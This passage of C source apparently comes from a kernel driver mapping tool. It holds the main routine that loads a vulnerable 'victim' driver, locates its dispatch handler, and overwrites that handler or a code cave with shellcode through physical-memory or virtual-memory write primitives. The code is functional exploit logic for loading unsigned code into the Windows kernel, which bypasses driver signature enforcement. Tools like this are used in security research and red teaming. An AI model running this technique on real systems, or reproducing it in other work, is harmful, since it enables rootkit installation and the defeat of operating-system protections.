                originalEntry,
                ScSize);
        }

        printf_s(restored ? "[+] Victim bytes restored after failure\r\n"
            : "[!] Could not restore victim bytes, expect instability\r\n");
    }

    if (originalStager)
        supHeapFree(originalStager);
    if (originalEntry)
        supHeapFree(originalEntry);

    if (victimDeviceHandle) {
        NtClose(victimDeviceHandle);
        victimDeviceHandle = NULL;
    }

    return bSuccess;
}

/*
* KDUMapDriver
*
* Purpose:
*
* Run mapper.
*
*/
BOOL KDUMapDriver(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ImageBase)
{
    BOOL bSuccess = FALSE;
    ULONG_PTR targetAddress = 0;
    PVOID pvShellCode = NULL;

    KDU_VICTIM_PROVIDER* victimProv;

    VICTIM_IMAGE_INFORMATION vi;
    VICTIM_DRIVER_INFORMATION vdi;
    KDU_PHYSMEM_ENUM_PARAMS enumParams;
    VICTIM_LOAD_PARAMETERS viLoadParams;

    ULONG dispatchOffset = 0;
    ULONG cbShellCode = ScSizeOf(Context->ShellVersion, NULL);

    FUNCTION_ENTER_MSG(__FUNCTION__);

    victimProv = Context->Victim;

    do {

        viLoadParams.Provider = victimProv;

        //
        // Load victim driver.
        //
        if (VpCreate(victimProv,
            Context->ModuleBase,
            NULL,
            VpLoadDriverCallback,
            &viLoadParams))
        {
            printf_s("[+] Successfully loaded victim driver\r\n");
        }
        else {
            supShowWin32Error("[!] Cannot load victim target", GetLastError());
            break;
        }

        //
        // Query all required victim information.
        //
        RtlSecureZeroMemory(&vi, sizeof(vi));
        printf_s("[+] Query victim image information\r\n");

        if (VpQueryInformation(
            Context->Victim,
            VictimImageInformation,
            &vi,
            sizeof(vi)))
        {
            dispatchOffset = vi.DispatchOffset;

            //
            // Optional caller override of the signature-matched RVA (for stale signatures).
            // Currently unused.
            //
            if (Context->DispatchRva != 0) {
                ULONG overrideRva = (ULONG)Context->DispatchRva;
                printf_s("[+] Victim dispatch RVA override: 0x%lX (signature said 0x%lX)\r\n",
                    overrideRva, dispatchOffset);
                dispatchOffset = overrideRva;
                vi.DispatchOffset = overrideRva;
                vi.DispatchPageOffset = overrideRva & 0xfff;
                vi.JumpValue = (ULONG)(LONG)((overrideRva & ~0xfffu) - overrideRva - 5);
            }

            RtlSecureZeroMemory(&vdi, sizeof(vdi));
            printf_s("[+] Query victim loaded driver layout\r\n");

            if (VpQueryInformation(
                Context->Victim,
                VictimDriverInformation,
                &vdi,
                sizeof(vdi)))
            {
                printf_s("[+] Victim layout: base 0x%llX size 0x%lX, dispatch offset 0x%lX\r\n",
                    vdi.LoadedImageBase, vdi.ImageSize, dispatchOffset);

                if (vdi.ImageSize == 0 || (ULONGLONG)dispatchOffset + 5 > vdi.ImageSize) {
                    supPrintfEvent(kduEventError,
                        "[!] Dispatch offset 0x%lX outside victim image (size 0x%lX), abort\r\n",
                        dispatchOffset, vdi.ImageSize);
                    break;
                }

                //
                // Stager lands at the dispatch page head when it would cross a page, 
                // otherwise at the dispatch itself. Must fit the image.
                //
                if (Context->Provider->LoadData->RootTableFromLowStub ||
                    Context->Provider->LoadData->PreferPhysical)
                {
                    ULONG_PTR stagerRva;

                    if ((SIZE_T)vi.DispatchPageOffset + cbShellCode > PAGE_SIZE)
                        stagerRva = dispatchOffset - vi.DispatchPageOffset;
                    else
                        stagerRva = dispatchOffset;

                    if ((ULONGLONG)stagerRva + cbShellCode > vdi.ImageSize) {
                        supPrintfEvent(kduEventError,
                            "[!] Stager at rva 0x%llX (+0x%lX) past image end, abort\r\n",
                            (ULONG64)stagerRva, cbShellCode);
                        break;
                    }
                }

                targetAddress = vdi.LoadedImageBase + dispatchOffset;
            }
            else {
                supShowWin32Error("[!] Cannot query victim driver layout", GetLastError());
                break;
            }

        }
        else
        {
            supShowWin32Error("[!] Cannot query victim image information", GetLastError());
            break;
        }

        printf_s("[+] Victim target address 0x%llX\r\n", targetAddress);

        HANDLE sectionHandle = NULL, readyEventHandle = NULL;

        //
        // Prepare shellcode, signal event and shared section.
        //
        if (!KDUDriverMapInit(Context,
            ImageBase,
            &pvShellCode,
            &sectionHandle,
            &readyEventHandle))
        {
            break;
        }

        //
        // Select proper handling depending on exploitable driver type.
        //
        if (Context->Provider->LoadData->PhysMemoryBruteForce) {

            //
            // 1. Physical memory mapping via MmMapIoSpace(Ex)
            //
            RtlSecureZeroMemory(&enumParams, sizeof(enumParams));

            enumParams.DeviceHandle = Context->DeviceHandle;
            enumParams.ReadPhysicalMemory = Context->Provider->Callbacks.ReadPhysicalMemory;
            enumParams.WritePhysicalMemory = Context->Provider->Callbacks.WritePhysicalMemory;

            enumParams.DispatchSignature = Context->Victim->Data.DispatchSignature;
            enumParams.DispatchSignatureLength = Context->Victim->Data.DispatchSignatureLength;

            enumParams.DispatchHandlerOffset = vi.DispatchOffset;
            enumParams.DispatchHandlerPageOffset = vi.DispatchPageOffset;
            enumParams.JmpAddress = vi.JumpValue;

            bSuccess = KDUpMapDriverPhysicalBruteForce(Context,
                pvShellCode,
                cbShellCode,
                sectionHandle,
                readyEventHandle,
                &enumParams);
        }
        else
            if (Context->Provider->LoadData->RootTableFromLowStub || Context->Provider->LoadData->PreferPhysical) {
                //
                // 2. Physical section access type driver with virt2phys translation available.
                //
                bSuccess = KDUpMapDriverPhysicalTranslate(Context,
                    pvShellCode,
                    cbShellCode,
                    sectionHandle,
                    readyEventHandle,
                    &vi,
                    targetAddress);

            }
            else {
                //
                // 3. Direct VM write primitive available.
                //

                BOOL usingCave = FALSE;
                ULONG caveRva = 0;
                ULONG_PTR stagerAddress = targetAddress;

                if (KDUpFindCodeCave(Context->Victim->Data.VictimImage,
                    cbShellCode,
                    &caveRva))
                {
                    if ((ULONGLONG)caveRva + cbShellCode <= vdi.ImageSize) {
                        stagerAddress = vdi.LoadedImageBase + caveRva;
                        usingCave = TRUE;
                        printf_s("[+] Code cave: rva 0x%lX -> 0x%llX, shellcode 0x%lX bytes\r\n",
                            caveRva, stagerAddress, cbShellCode);
                    }
                    else {
                        supPrintfEvent(kduEventWarning,
                            "[~] Code cave 0x%lX outside victim image, using entry overwrite\r\n", caveRva);
                    }
                }
                else {
                    supPrintfEvent(kduEventWarning,
                        "[~] No code cave for 0x%lX bytes, using entry overwrite\r\n", cbShellCode);
                }

                if (!usingCave && (ULONGLONG)dispatchOffset + cbShellCode > vdi.ImageSize) {

                    supPrintfEvent(kduEventError,
                        "[!] No cave and 0x%lX bytes at rva 0x%lX run past image end, abort\r\n",
                        cbShellCode, dispatchOffset);

                    if (readyEventHandle)
                        CloseHandle(readyEventHandle);
                    if (sectionHandle)
                        NtClose(sectionHandle);

                    break;
                }

                bSuccess = KDUpMapDriverDirectVM(Context,
                    pvShellCode,
                    cbShellCode,
                    sectionHandle,
                    readyEventHandle,
                    targetAddress,
                    stagerAddress);

            }

        if (readyEventHandle)
            CloseHandle(readyEventHandle);
        if (sectionHandle)
            NtClose(sectionHandle);

    } while (FALSE);

    //
    // Cleanup.
    //
    if (VpRelease(victimProv, NULL)) {
        printf_s("[+] Victim released\r\n");
    }

    if (pvShellCode)
        ScFree(pvShellCode, ScSizeOf(Context->ShellVersion, NULL));

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bSuccess;
}
